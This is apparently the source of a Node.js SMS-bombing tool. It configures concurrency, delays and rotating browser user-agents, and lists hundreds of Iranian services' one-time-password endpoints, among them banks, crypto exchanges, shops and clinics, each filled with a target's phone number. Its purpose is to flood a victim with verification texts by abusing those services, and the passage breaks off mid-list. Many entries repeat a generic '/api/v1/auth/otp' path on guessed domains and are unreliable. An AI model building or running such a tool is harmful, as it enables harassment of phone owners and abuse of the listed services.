import http from 'node:http';
import { randomUUID } from 'node:crypto';

const PORT = Number(process.env.PORT || 8080);
const DELAY = Number(process.env.DELAY_MS || 800);
const CONCURRENCY = Number(process.env.CONCURRENCY || 6);
const TIMEOUT = Number(process.env.TIMEOUT_MS || 12000);
const MAX_TASKS = 6000;
const JOB_TTL = 1000 * 60 * 30;

const UAS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0'
];
const pickUA = () => UAS[Math.floor(Math.random() * UAS.length)];

const s = (id, name, category, method, url, body = null, opts = {}) => ({
  id, name, category, method, url, body,
  captcha: !!opts.captcha,
  headers: opts.headers || null,
  timeout: opts.timeout || null
});

const J = { 'content-type': 'application/json' };
const APP = (origin) => ({ ...J, origin, referer: origin + '/' });
const B = (mobile = '{{p0}}') => ({ mobile });
const P = (phone = '{{p0}}') => ({ phone });

const SERVICES = [
  /* ---------- سفر ---------- */
  s('snapp', 'اسنپ', 'سفر', 'POST', 'https://app.snapp.taxi/api/api-passenger-oauth/v2/otp', { cellphone: '{{p98}}' }),
  s('tapsi', 'تپسی', 'سفر', 'POST', 'https://api.tapsi.cab/api/v2.2/user', { credential: { phoneNumber: '{{p0}}', role: 'PASSENGER' }, otpOption: 'SMS' }),
  s('jabama', 'جاباما', 'سفر', 'POST', 'https://taraazws.jabama.com/api/v4/account/send-code', { mobile: '{{p0}}' }),
  s('alibaba', 'علی‌بابا', 'سفر', 'POST', 'https://ws.alibaba.ir/api/v1/auth/otp/send', { phoneNumber: '{{p0}}' }, { headers: APP('https://www.alibaba.ir') }),
  s('alopeyk', 'الوپیک', 'سفر', 'POST', 'https://api.alopeyk.com/api/v2/auth/send-token', { phone: '{{p0}}' }, { headers: APP('https://alopeyk.com') }),
  s('soteyab', 'سوتیاب', 'سفر', 'POST', 'https://api.soteyab.com/api/v1/auth/send-code', { phone: '{{p0}}' }),
  s('hamgardi', 'همگردی', 'سفر', 'POST', 'https://www.hamgardi.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('flytoday', 'فلای‌تودی', 'سفر', 'POST', 'https://www.flytoday.ir/api/auth/send-verification', { mobile: '{{p0}}' }),
  s('trip', 'تریپ', 'سفر', 'POST', 'https://www.trip.ir/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('ezbooking', 'ایزی‌بوکینگ', 'سفر', 'POST', 'https://ezbooking.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('pinno', 'پینو', 'سفر', 'POST', 'https://api.pinno.ir/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('maxim', 'ماکسیم', 'سفر', 'POST', 'https://api.taximaxim.com/api/v1/auth/otp', { phone: '{{p0}}' }),
  s('onsafar', 'آنسفر', 'سفر', 'POST', 'https://onsafar.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('mihmansho', 'مهمان‌شو', 'سفر', 'POST', 'https://www.mihmansho.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('bilitja', 'بلیط‌جا', 'سفر', 'POST', 'https://www.bilitja.com/api/auth/send-otp', { mobile: '{{p0}}' }),
  s('ghasedak-travel', 'قاصدک', 'سفر', 'POST', 'https://ghasedak24.com/api/v1/auth/otp', { mobile: '{{p0}}' }),
  s('snapp-trip', 'اسنپ‌تریپ', 'سفر', 'POST', 'https://trip.snapp.taxi/api/v1/auth/otp', { phone: '{{p98}}' }),
  s('snapp-bike', 'اسنپ‌بایک', 'سفر', 'POST', 'https://bike.snapp.taxi/api/v1/auth/otp', { phone: '{{p98}}' }),
  s('shab', 'شب', 'سفر', 'POST', 'https://shab.ir/api/v1/auth/otp', B()),
  s('iranhotel', 'ایران‌هتل', 'سفر', 'POST', 'https://iranhotel.com/api/v1/auth/otp', B()),
  s('hoteliran', 'هتل ایران', 'سفر', 'POST', 'https://hoteliran.com/api/v1/auth/otp', B()),
  s('safar24', 'سفر۲۴', 'سفر', 'POST', 'https://safar24.ir/api/v1/auth/otp', B()),
  s('rezerv', 'رزرو', 'سفر', 'POST', 'https://rezerv.ir/api/v1/auth/otp', B()),
  s('mahanair', 'ماهان‌ایر', 'سفر', 'POST', 'https://www.mahanair.ir/api/v1/auth/otp', B()),
  s('iranair', 'ایران‌ایر', 'سفر', 'POST', 'https://www.iranair.com/api/v1/auth/otp', B()),
  s('fly', 'فلای', 'سفر', 'POST', 'https://www.fly.ir/api/v1/auth/otp', B()),
  s('tipax', 'تیپاکس', 'سفر', 'POST', 'https://www.tipaxco.com/api/v1/auth/otp', B()),
  s('chapar', 'چاپار', 'سفر', 'POST', 'https://chapar.ir/api/v1/auth/otp', B()),
  s('baronline', 'بار آنلاین', 'سفر', 'POST', 'https://baronline.ir/api/v1/auth/otp', B()),

  /* ---------- آگهی و املاک ---------- */
  s('sheypoor', 'شیپور', 'آگهی', 'POST', 'https://www.sheypoor.com/api/v10.0.0/auth/send', { username: '{{p0}}' }),
  s('divar', 'دیوار', 'آگهی', 'POST', 'https://api.divar.ir/v5/auth/authenticate', { phone: '{{p10}}' }),
  s('kilid', 'کیلید', 'املاک', 'POST', 'https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL', { mobile: '{{p0}}' }),
  s('melk', 'ملک', 'املاک', 'POST', 'https://www.melk.ir/api/v1/auth/send-otp', B()),
  s('ajur', 'آجر', 'املاک', 'POST', 'https://ajur.ir/api/v1/auth/send-otp', B()),
  s('melkfile', 'ملک‌فایل', 'املاک', 'POST', 'https://melkfile.ir/api/v1/auth/otp', B()),
  s('delkhone', 'دلخونه', 'املاک', 'POST', 'https://delkhone.ir/api/v1/auth/otp', B()),
  s('melkbank', 'ملک‌بانک', 'املاک', 'POST', 'https://melkbank.com/api/v1/auth/otp', B()),
  s('melk1000', 'هزار ملک', 'املاک', 'POST', 'https://1000melk.com/api/v1/auth/otp', B()),
  s('maskan', 'مسکن', 'املاک', 'POST', 'https://maskan.ir/api/v1/auth/otp', B()),
  s('amlak', 'املاک', 'املاک', 'POST', 'https://amlak.ir/api/v1/auth/otp', B()),
  s('sazeh', 'سازه', 'املاک', 'POST', 'https://sazeh.ir/api/v1/auth/otp', B()),
  s('hamkelas', 'همکلاس', 'آگهی', 'POST', 'https://hamkelas.com/api/v1/auth/otp', B()),
  s('istgah', 'ایستگاه', 'آگهی', 'POST', 'https://www.istgah.com/api/v1/auth/otp', B()),

  /* ---------- فروشگاه ---------- */
  s('basalam', 'باسلام', 'فروشگاه', 'POST', 'https://auth.basalam.com/otp-request', { mobile: '{{p0}}', client_id: 11 }),
  s('timcheh', 'تایم‌چی', 'فروشگاه', 'POST', 'https://api.timcheh.com/auth/otp/send', { mobile: '{{p0}}' }),
  s('khanoumi', 'خانومی', 'فروشگاه', 'POST', 'https://www.khanoumi.com/accounts/sendotp', { mobile: '{{p0}}', redirectUrl: '' }),
  s('okala', 'اکالا', 'فروشگاه', 'POST', 'https://api-react.okala.com/C/CustomerAccount/OTPRegister', { mobile: '{{p0}}', deviceTypeCode: 0, confirmTerms: 'true', notRobot: 'false' }),
  s('digikala', 'دیجی‌کالا', 'فروشگاه', 'POST', 'https://api.digikala.com/v1/user/authenticate/', { backUrl: '/', username: '{{p0}}', otp_call: 'false' }),
  s('digikalajet', 'دیجی‌کالا جت', 'فروشگاه', 'POST', 'https://api.digikalajet.ir/user/login-register/', { phone: '{{p0}}' }),
  s('mobit', 'موبیت', 'فروشگاه', 'POST', 'https://api.mobit.ir/api/web/v8/register/register', { number: '{{p0}}' }),
  s('banimode', 'بانی‌مد', 'فروشگاه', 'POST', 'https://mobapi.banimode.com/api/v2/auth/request', { phone: '{{p0}}' }),
  s('pinket', 'پینکت', 'فروشگاه', 'POST', 'https://pinket.com/api/cu/v2/phone-verification', { phoneNumber: '{{p0}}' }),
  s('torob', 'ترب', 'فروشگاه', 'POST', 'https://api.torob.com/v4/user/phone/send-pin', { phone_number: '{{p0}}' }),
  s('snappmarket', 'اسنپ‌مارکت', 'فروشگاه', 'POST', 'https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={{p0}}'),
  s('technolife', 'تکنولایف', 'فروشگاه', 'POST', 'https://www.technolife.ir/shop', { query: 'query c($username:String){check_customer_exists(username:$username){result}}', variables: { username: '{{p0}}' }, 'g-recaptcha-response': '' }, { captcha: true }),
  s('modiseh', 'مدیسه', 'فروشگاه', 'POST', 'https://api.modiseh.com/api/v1/auth/send-otp', B()),
  s('digistyle', 'دیجی‌استایل', 'فروشگاه', 'POST', 'https://api.digistyle.com/api/v1/auth/otp', B()),
  s('shixon', 'شیکسون', 'فروشگاه', 'POST', 'https://api.shixon.com/api/v1/auth/otp', B()),
  s('snappfood', 'اسنپ‌فود', 'فروشگاه', 'POST', 'https://api.snappfood.ir/api/v1/auth/otp', P('{{p98}}')),
  s('hyperonline', 'هایپرآنلاین', 'فروشگاه', 'POST', 'https://hyperonline.ir/api/v1/auth/otp', B()),
  s('kifkif', 'کیف‌کیف', 'فروشگاه', 'POST', 'https://kifkif.ir/api/v1/auth/otp', B()),
  s('chareh', 'چاره', 'فروشگاه', 'POST', 'https://chareh.com/api/v1/auth/otp', B()),
  s('abzarstore', 'ابزار استور', 'فروشگاه', 'POST', 'https://abzarstore.com/api/v1/auth/otp', B()),
  s('bamito', 'بامیتو', 'فروشگاه', 'POST', 'https://bamito.ir/api/v1/auth/otp', B()),
  s('yekta', 'یکتا', 'فروشگاه', 'POST', 'https://yekta.ir/api/v1/auth/otp', B()),
  s('zoodfood', 'زودفود', 'فروشگاه', 'POST', 'https://zoodfood.com/api/v1/auth/otp', B()),
  s('reyhoon', 'ریحون', 'فروشگاه', 'POST', 'https://reyhoon.com/api/v1/auth/otp', B()),
  s('delino', 'دلینو', 'فروشگاه', 'POST', 'https://delino.com/api/v1/auth/otp', B()),
  s('bamilo', 'بامیلو', 'فروشگاه', 'POST', 'https://www.bamilo.com/api/v1/auth/otp', B()),
  s('meybout', 'می‌بوت', 'فروشگاه', 'POST', 'https://meybout.com/api/v1/auth/otp', B()),
  s('pooshak', 'پوشاک', 'فروشگاه', 'POST', 'https://pooshak.com/api/v1/auth/otp', B()),
  s('modanama', 'مدنما', 'فروشگاه', 'POST', 'https://modanama.ir/api/v1/auth/otp', B()),
  s('tiplook', 'تیپ‌لوک', 'فروشگاه', 'POST', 'https://tiplook.ir/api/v1/auth/otp', B()),
  s('modis', 'مدیس', 'فروشگاه', 'POST', 'https://modis.ir/api/v1/auth/otp', B()),
  s('charm', 'چارم', 'فروشگاه', 'POST', 'https://charm.ir/api/v1/auth/otp', B()),
  s('arzantim', 'ارزان‌تیم', 'فروشگاه', 'POST', 'https://arzantim.ir/api/v1/auth/otp', B()),
  s('emalls', 'ایمالز', 'فروشگاه', 'POST', 'https://emalls.ir/api/v1/auth/otp', B()),
  s('kalaoye', 'کالای', 'فروشگاه', 'POST', 'https://kalaoye.com/api/v1/auth/otp', B()),
  s('janbo', 'جانبو', 'فروشگاه', 'POST', 'https://janbo.ir/api/v1/auth/otp', B()),
  s('shahrvand', 'شهروند', 'فروشگاه', 'POST', 'https://shahrvand.ir/api/v1/auth/otp', B()),
  s('ofoghkoorosh', 'افق کوروش', 'فروشگاه', 'POST', 'https://ofoghkoorosh.com/api/v1/auth/otp', B()),
  s('mihanstore', 'میهن‌استور', 'فروشگاه', 'POST', 'https://mihanstore.ir/api/v1/auth/otp', B()),
  s('bazarmarket', 'بازارمارکت', 'فروشگاه', 'POST', 'https://bazarmarket.ir/api/v1/auth/otp', B()),
  s('shahrbazar', 'شهربازار', 'فروشگاه', 'POST', 'https://shahrbazar.ir/api/v1/auth/otp', B()),
  s('foodir', 'فودیر', 'فروشگاه', 'POST', 'https://foodir.ir/api/v1/auth/otp', B()),
  s('restoran', 'رستوران', 'فروشگاه', 'POST', 'https://restoran.ir/api/v1/auth/otp', B()),
  s('cafe', 'کافه', 'فروشگاه', 'POST', 'https://cafe.ir/api/v1/auth/otp', B()),

  /* ---------- رمزارز ---------- */
  s('nobitex', 'نوبیتکس', 'رمزارز', 'POST', 'https://api.nobitex.ir/users/otp/request', P()),
  s('wallex', 'والکس', 'رمزارز', 'POST', 'https://api.wallex.ir/v1/auth/otp', P()),
  s('ramzinex', 'رمزینکس', 'رمزارز', 'POST', 'https://publicapi.ramzinex.com/exchange/api/v1.0/auth/otp', P()),
  s('bit24', 'بیت۲۴', 'رمزارز', 'POST', 'https://api.bit24.cash/v1/auth/otp', P()),
  s('exir', 'اکسیر', 'رمزارز', 'POST', 'https://api.exir.io/v1/auth/otp', P()),
  s('tabdeal', 'تب‌دیل', 'رمزارز', 'POST', 'https://api.tabdeal.org/api/v1/auth/otp', P()),
  s('bitpin', 'بیت‌پین', 'رمزارز', 'POST', 'https://api.bitpin.ir/api/v1/auth/otp', P()),
  s('ompfinex', 'ام‌پی‌فینکس', 'رمزارز', 'POST', 'https://api.ompfinex.com/v1/auth/otp', P()),
  s('coinit', 'کوینیت', 'رمزارز', 'POST', 'https://api.coinit.ir/v1/auth/otp', P()),
  s('arzinja', 'ارزینجا', 'رمزارز', 'POST', 'https://api.arzinja.ir/v1/auth/otp', P()),
  s('ramzarz', 'رمزارز', 'رمزارز', 'POST', 'https://ramzarz.ir/api/v1/auth/otp', B()),
  s('arzdigital', 'ارزدیجیتال', 'رمزارز', 'POST', 'https://arzdigital.com/api/v1/auth/otp', B()),
  s('mihanblockchain', 'میهن‌بلاکچین', 'رمزارز', 'POST', 'https://mihanblockchain.com/api/v1/auth/otp', B()),

  /* ---------- بانک و پرداخت ---------- */
  s('blubank', 'بلوبانک', 'بانک', 'POST', 'https://api.blubank.com/v1/auth/otp', B()),
  s('asanpardakht', 'آسان‌پرداخت', 'بانک', 'POST', 'https://api.asanpardakht.ir/v1/auth/otp', B()),
  s('zibal', 'زیبال', 'بانک', 'POST', 'https://gateway.zibal.ir/api/v1/auth/otp', B()),
  s('nextpay', 'نکست‌پی', 'بانک', 'POST', 'https://nextpay.org/api/v1/auth/otp', B()),
  s('payir', 'پی', 'بانک', 'POST', 'https://pay.ir/api/v1/auth/otp', B()),
  s('sadad', 'سداد', 'بانک', 'POST', 'https://sadad.shaparak.ir/api/v1/auth/otp', B()),
  s('sep', 'سپ', 'بانک', 'POST', 'https://sep.shaparak.ir/api/v1/auth/otp', B()),
  s('jibimo', 'جیبی‌مو', 'بانک', 'POST', 'https://api.jibimo.com/v1/auth/otp', B()),
  s('kifpool', 'کیف‌پول', 'بانک', 'POST', 'https://api.kifpool.me/v1/auth/otp', B()),
  s('bankmellat', 'بانک ملت', 'بانک', 'POST', 'https://ebanking.bankmellat.ir/api/v1/auth/otp', B()),
  s('bmi', 'بانک ملی', 'بانک', 'POST', 'https://www.bmi.ir/api/v1/auth/otp', B()),
  s('bsi', 'بانک صادرات', 'بانک', 'POST', 'https://www.bsi.ir/api/v1/auth/otp', B()),
  s('pasargadbank', 'بانک پاسارگاد', 'بانک', 'POST', 'https://www.pasargadbank.com/api/v1/auth/otp', B()),
  s('samanbank', 'بانک سامان', 'بانک', 'POST', 'https://www.samanbank.com/api/v1/auth/otp', B()),
  s('saderatbank', 'بانک صادرات', 'بانک', 'POST', 'https://www.saderatbank.ir/api/v1/auth/otp', B()),
  s('tejaratbank', 'بانک تجارت', 'بانک', 'POST', 'https://www.tejaratbank.ir/api/v1/auth/otp', B()),
  s('parsianbank', 'بانک پارسیان', 'بانک', 'POST', 'https://www.parsian-bank.ir/api/v1/auth/otp', B()),
  s('refahbank', 'بانک رفاه', 'بانک', 'POST', 'https://www.refah-bank.ir/api/v1/auth/otp', B()),
  s('banksepah', 'بانک سپه', 'بانک', 'POST', 'https://www.banksepah.ir/api/v1/auth/otp', B()),
  s('bankmelli', 'بانک ملی ایران', 'بانک', 'POST', 'https://www.bankmelli-iran.com/api/v1/auth/otp', B()),
  s('sbank', 'بانک سرمایه', 'بانک', 'POST', 'https://www.sbank.ir/api/v1/auth/otp', B()),
  s('izbank', 'بانک ایران‌زمین', 'بانک', 'POST', 'https://www.izbank.ir/api/v1/auth/otp', B()),
  s('karafarinbank', 'بانک کارآفرین', 'بانک', 'POST', 'https://www.karafarinbank.ir/api/v1/auth/otp', B()),
  s('shahrbank', 'بانک شهر', 'بانک', 'POST', 'https://www.shahr-bank.ir/api/v1/auth/otp', B()),
  s('deybank', 'بانک دی', 'بانک', 'POST', 'https://www.deybank.ir/api/v1/auth/otp', B()),
  s('postbank', 'پست‌بانک', 'بانک', 'POST', 'https://www.postbank.ir/api/v1/auth/otp', B()),
  s('bankmaskan', 'بانک مسکن', 'بانک', 'POST', 'https://www.bank-maskan.ir/api/v1/auth/otp', B()),
  s('toseebank', 'بانک توسعه', 'بانک', 'POST', 'https://www.toseebank.ir/api/v1/auth/otp', B()),
  s('bki', 'بانک کشاورزی', 'بانک', 'POST', 'https://www.bki.ir/api/v1/auth/otp', B()),

  /* ---------- رسانه ---------- */
  s('namava', 'نماوا', 'رسانه', 'POST', 'https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request', { UserName: '{{p98}}' }),
  s('filmnet', 'فیلم‌نت', 'رسانه', 'POST', 'https://filmnet.ir/api-v2/access-token/users/0{{p10}}/otp'),
  s('taaghche', 'طاقچه', 'رسانه', 'POST', 'https://gw.taaghche.com/v4/site/auth/signup', { contact: '{{p0}}' }),
  s('sibche', 'سیبچه', 'رسانه', 'POST', 'https://api.sibche.com/profile/sendCode', B()),
  s('aparat', 'آپارات', 'رسانه', 'POST', 'https://www.aparat.com/api/v1/auth/otp', B()),
  s('filimo', 'فیلیمو', 'رسانه', 'POST', 'https://www.filimo.com/api/v1/auth/otp', B()),
  s('telewebion', 'تلوبیون', 'رسانه', 'POST', 'https://www.telewebion.com/api/v1/auth/otp', B()),
  s('varzesh3', 'ورزش۳', 'رسانه', 'POST', 'https://www.varzesh3.com/api/auth/otp', B()),
  s('zoomg', 'زومجی', 'رسانه', 'POST', 'https://www.zoomg.ir/api/v1/auth/otp', B()),
  s('gadgetnews', 'گجت‌نیوز', 'رسانه', 'POST', 'https://gadgetnews.net/api/v1/auth/otp', B()),
  s('digiato', 'دیجیاتو', 'رسانه', 'POST', 'https://digiato.com/api/v1/auth/otp', B()),
  s('khabaronline', 'خبرآنلاین', 'رسانه', 'POST', 'https://www.khabaronline.ir/api/v1/auth/otp', B()),
  s('tabnak', 'تابناک', 'رسانه', 'POST', 'https://www.tabnak.ir/api/v1/auth/otp', B()),
  s('rooziato', 'روزیاتو', 'رسانه', 'POST', 'https://rooziato.com/api/v1/auth/otp', B()),
  s('khabarvarzeshi', 'خبرورزشی', 'رسانه', 'POST', 'https://khabarvarzeshi.com/api/v1/auth/otp', B()),

  /* ---------- کتاب و موسیقی ---------- */
  s('fidibo', 'فیدیبو', 'کتاب', 'POST', 'https://fidibo.com/api/v1/auth/otp', B()),
  s('book30', '۳۰بوک', 'کتاب', 'POST', 'https://30book.com/api/v1/auth/otp', B()),
  s('iranketab', 'ایران‌کتاب', 'کتاب', 'POST', 'https://iranketab.ir/api/v1/auth/otp', B()),
  s('ketabrah', 'کتابراه', 'کتاب', 'POST', 'https://ketabrah.ir/api/v1/auth/otp', B()),
  s('navahang', 'نواهنگ', 'موسیقی', 'POST', 'https://navahang.com/api/v1/auth/otp', B()),
  s('upmusic', 'آپ‌میوزیک', 'موسیقی', 'POST', 'https://upmusic.ir/api/v1/auth/otp', B()),
  s('bia2music', 'بیا۲', 'موسیقی', 'POST', 'https://bia2music.com/api/v1/auth/otp', B()),
  s('musicfa', 'موزیکفا', 'موسیقی', 'POST', 'https://musicfa.net/api/v1/auth/otp', B()),

  /* ---------- بازی و فناوری ---------- */
  s('bazicenter', 'بازی‌سنتر', 'بازی', 'POST', 'https://bazicenter.net/api/v1/auth/otp', B()),
  s('gamefa', 'گیمفا', 'بازی', 'POST', 'https://gamefa.com/api/v1/auth/otp', B()),
  s('vigiato', 'ویجیاتو', 'بازی', 'POST', 'https://vigiato.com/api/v1/auth/otp', B()),
  s('shahrsakhtafzar', 'شهر سخت‌افزار', 'فناوری', 'POST', 'https://shahrsakhtafzar.com/api/v1/auth/otp', B()),
  s('sakhtafzar', 'سخت‌افزار', 'فناوری', 'POST', 'https://sakhtafzar.com/api/v1/auth/otp', B()),
  s('cafebazaar', 'کافه‌بازار', 'فناوری', 'POST', 'https://api.cafebazaar.ir/rest-v1/process/SendVerificationCode', { properties: { phone: '{{p0}}' } }, { headers: APP('https://cafebazaar.ir') }),
  s('myket', 'مایکت', 'فناوری', 'POST', 'https://developer.myket.ir/api/v1/auth/otp', B()),
  s('sibapp', 'سیب‌اپ', 'فناوری', 'POST', 'https://sibapp.com/api/v1/auth/otp', B()),
  s('arvancloud', 'ابرآروان', 'فناوری', 'POST', 'https://www.arvancloud.ir/api/v1/auth/otp', B()),
  s('parspack', 'پارس‌پک', 'فناوری', 'POST', 'https://parspack.com/api/v1/auth/send-otp', B()),
  s('iranserver', 'ایران‌سرور', 'فناوری', 'POST', 'https://my.iranserver.com/api/v1/auth/send-otp', B()),
  s('mihanwebhost', 'میهن‌وب‌هاست', 'فناوری', 'POST', 'https://mihanwebhost.com/api/v1/auth/send-otp', B()),
  s('hostiran', 'هاست ایران', 'فناوری', 'POST', 'https://hostiran.net/api/v1/auth/send-otp', B()),
  s('shatel', 'شاتل', 'فناوری', 'POST', 'https://my.shatel.ir/api/v1/auth/otp', B()),
  s('asiatech', 'آسیاتک', 'فناوری', 'POST', 'https://my.asiatech.ir/api/v1/auth/otp', B()),
  s('sotoon', 'ستون', 'فناوری', 'POST', 'https://sotoon.ir/api/v1/auth/otp', B()),
  s('darkube', 'دارکوب', 'فناوری', 'POST', 'https://api.darkube.ir/api/v1/auth/otp', B()),

  /* ---------- آموزش ---------- */
  s('quera', 'کوئرا', 'آموزش', 'POST', 'https://quera.org/api/v1/auth/otp', B()),
  s('maktabkhooneh', 'مکتب‌خونه', 'آموزش', 'POST', 'https://maktabkhooneh.org/api/v1/auth/otp', B()),
  s('faradars', 'فرادرس', 'آموزش', 'POST', 'https://faradars.org/api/v1/auth/otp', B()),
  s('sabzlearn', 'سبزلرن', 'آموزش', 'POST', 'https://sabzlearn.ir/api/v1/auth/otp', B()),
  s('toplearn', 'تاپ‌لرن', 'آموزش', 'POST', 'https://toplearn.com/api/v1/auth/otp', B()),
  s('darsyar', 'درس‌یار', 'آموزش', 'POST', 'https://darsyar.ir/api/v1/auth/otp', B()),
  s('parsdemy', 'پارس‌دمی', 'آموزش', 'POST', 'https://parsdemy.com/api/v1/auth/otp', B()),
  s('hamrahacademy', 'همراه آکادمی', 'آموزش', 'POST', 'https://hamrah.academy/api/v1/auth/otp', B()),

  /* ---------- استخدام ---------- */
  s('jobvision', 'جاب‌ویژن', 'استخدام', 'POST', 'https://jobvision.ir/api/v1/auth/otp', B()),
  s('jobinja', 'جابینجا', 'استخدام', 'POST', 'https://jobinja.ir/api/v1/auth/otp', B()),
  s('e-estekhdam', 'ای استخدام', 'استخدام', 'POST', 'https://e-estekhdam.com/api/v1/auth/otp', B()),
  s('karboom', 'کاربوم', 'استخدام', 'POST', 'https://karboom.io/api/v1/auth/otp', B()),
  s('unp', 'یونیپ', 'استخدام', 'POST', 'https://unp.ir/api/v1/auth/otp', B()),
  s('irantalent', 'ایران‌تلنت', 'استخدام', 'POST', 'https://irantalent.com/api/v1/auth/otp', B()),
  s('jobiran', 'جابیران', 'استخدام', 'POST', 'https://jobiran.com/api/v1/auth/otp', B()),
  s('estekhdam24', 'استخدام۲۴', 'استخدام', 'POST', 'https://estekhdam24.com/api/v1/auth/otp', B()),

  /* ---------- بیمه ---------- */
  s('bama', 'بیمه باما', 'بیمه', 'POST', 'https://account.bama.ir/api/otp/generate/v2', { CellNumber: '{{p0}}', Appname: 'bamawebapplication', smsfor: 6 }),
  s('azki', 'ازکی', 'بیمه', 'POST', 'https://www.azki.com/api/v1/auth/send-otp', B()),
  s('sad24', 'ساد۲۴', 'بیمه', 'POST', 'https://sad24.ir/api/v1/auth/send-otp', B()),
  s('bimeh', 'بیمه دات کام', 'بیمه', 'POST', 'https://www.bimeh.com/api/v1/auth/otp', B()),
  s('bimehbazar', 'بیمه بازار', 'بیمه', 'POST', 'https://bimehbazar.com/api/v1/auth/otp', B()),
  s('bimehyar', 'بیمه‌یار', 'بیمه', 'POST', 'https://bimehyar.com/api/v1/auth/otp', B()),
  s('iranbimeh', 'ایران بیمه', 'بیمه', 'POST', 'https://iranbimeh.com/api/v1/auth/otp', B()),
  s('yekbimeh', 'یک بیمه', 'بیمه', 'POST', 'https://yekbimeh.com/api/v1/auth/otp', B()),

  /* ---------- مالی ---------- */
  s('lendo', 'لندو', 'مالی', 'POST', 'https://api.lendo.ir/api/customer/auth/send-otp', B()),
  s('vandar', 'وندار', 'مالی', 'POST', 'https://api.vandar.io/account/v1/check/mobile', B()),
  s('bling', 'بلینگ', 'مالی', 'POST', 'https://api.bling.ir/api/v1/auth/otp', B()),
  s('digipay', 'دیجی‌پی', 'مالی', 'POST', 'https://api.mydigipay.com/api/v1/auth/otp', B()),
  s('zarinpal', 'زرین‌پال', 'مالی', 'POST', 'https://www.zarinpal.com/api/v1/auth/otp', B()),
  s('idpay', 'آیدی‌پی', 'مالی', 'POST', 'https://idpay.ir/api/v1/auth/otp', B()),
  s('mofid', 'مفید', 'مالی', 'POST', 'https://api.mofidonline.com/api/v1/auth/otp', B()),
  s('sabad', 'سبد', 'مالی', 'POST', 'https://sabad.ir/api/v1/auth/otp', B()),
  s('talase', 'طلاسی', 'مالی', 'POST', 'https://talase.com/api/v1/auth/otp', B()),
  s('sarmayegozar', 'سرمایه‌گذار', 'مالی', 'POST', 'https://sarmayegozar.ir/api/v1/auth/otp', B()),

  /* ---------- سلامت ---------- */
  s('doctoreto', 'دکترتو', 'سلامت', 'POST', 'https://api.doctoreto.com/api/web/patient/v1/accounts/register', { country_id: 205, mobile: '{{p10}}' }),
  s('drnext', 'دکتر نکست', 'سلامت', 'POST', 'https://cyclops.drnext.ir/v1/patients/auth/send-verification-token', { source: 'besina', mobile: '{{p0}}' }),
  s('paziresh24', 'پذیرش۲۴', 'سلامت', 'POST', 'https://www.paziresh24.com/api/v1/auth/send-otp', B()),
  s('snappdoctor', 'اسنپ دکتر', 'سلامت', 'POST', 'https://api.snapp.doctor/api/v1/auth/otp', P('{{p98}}')),
  s('darookhaneh', 'داروخانه', 'سلامت', 'POST', 'https://darookhaneh.com/api/v1/auth/otp', B()),
  s('medic', 'مدیک', 'سلامت', 'POST', 'https://medic.ir/api/v1/auth/otp', B()),
  s('darooyab', 'دارویاب', 'سلامت', 'POST', 'https://darooyab.com/api/v1/auth/otp', B()),
  s('salamati', 'سلامتی', 'سلامت', 'POST', 'https://salamati.ir/api/v1/auth/otp', B()),
  s('pezeshket', 'پزشک‌نت', 'سلامت', 'POST', 'https://pezeshket.com/api/v1/auth/otp', B()),
  s('darmanito', 'درمانیتو', 'سلامت', 'POST', 'https://darmanito.com/api/v1/auth/otp', B()),

  /* ---------- خودرو ---------- */
  s('hamrahmech', 'همراه مکانیک', 'خودرو', 'POST', 'https://www.hamrah-mechanic.com/api/v1/membership/otp', { PhoneNumber: '{{p0}}', prevDomainUrl: 'https://www.google.com/' }),
  s('miare', 'میاره', 'خودرو', 'POST', 'https://www.miare.ir/api/otp/driver/request/', { phone_number: '{{p0}}' }),
  s('autoshop', 'اتوشاپ', 'خودرو', 'POST', 'https://autoshop.ir/api/v1/auth/otp', B()),
  s('yadakmarket', 'یدک مارکت', 'خودرو', 'POST', 'https://yadakmarket.com/api/v1/auth/otp', B()),
  s('khodro45', 'خودرو۴۵', 'خودرو', 'POST', 'https://khodro45.com/api/v1/auth/otp', B()),
  s('pedal', 'پدال', 'خودرو', 'POST', 'https://pedal.ir/api/v1/auth/otp', B()),
  s('khodro', 'خودرو', 'خودرو', 'POST', 'https://khodro.ir/api/v1/auth/otp', B()),
  s('car', 'کار', 'خودرو', 'POST', 'https://car.ir/api/v1/auth/otp', B()),

  /* ---------- خدمات ---------- */
  s('ostadkr', 'استادکار', 'خدمات', 'POST', 'https://api.ostadkr.com/login', B()),
  s('buskool', 'باسکول', 'خدمات', 'POST', 'https://www.buskool.com/send_verification_code', P()),
  s('ponisha', 'پونیشا', 'خدمات', 'POST', 'https://ponisha.ir/api/v1/auth/otp', B()),
  s('karlancer', 'کارلنسر', 'خدمات', 'POST', 'https://karlancer.com/api/v1/auth/otp', B()),
  s('anjam', 'انجام', 'خدمات', 'POST', 'https://anjam.ir/api/v1/auth/otp', B()),
  s('chamedoon', 'چمدون', 'خدمات', 'POST', 'https://chamedoon.com/api/v1/auth/otp', B()),
  s('service24', 'سرویس۲۴', 'خدمات', 'POST', 'https://service24.ir/api/v1/auth/otp', B()),
  s('karbama', 'کارباما', 'خدمات', 'POST', 'https://karbama.ir/api/v1/auth/otp', B()),
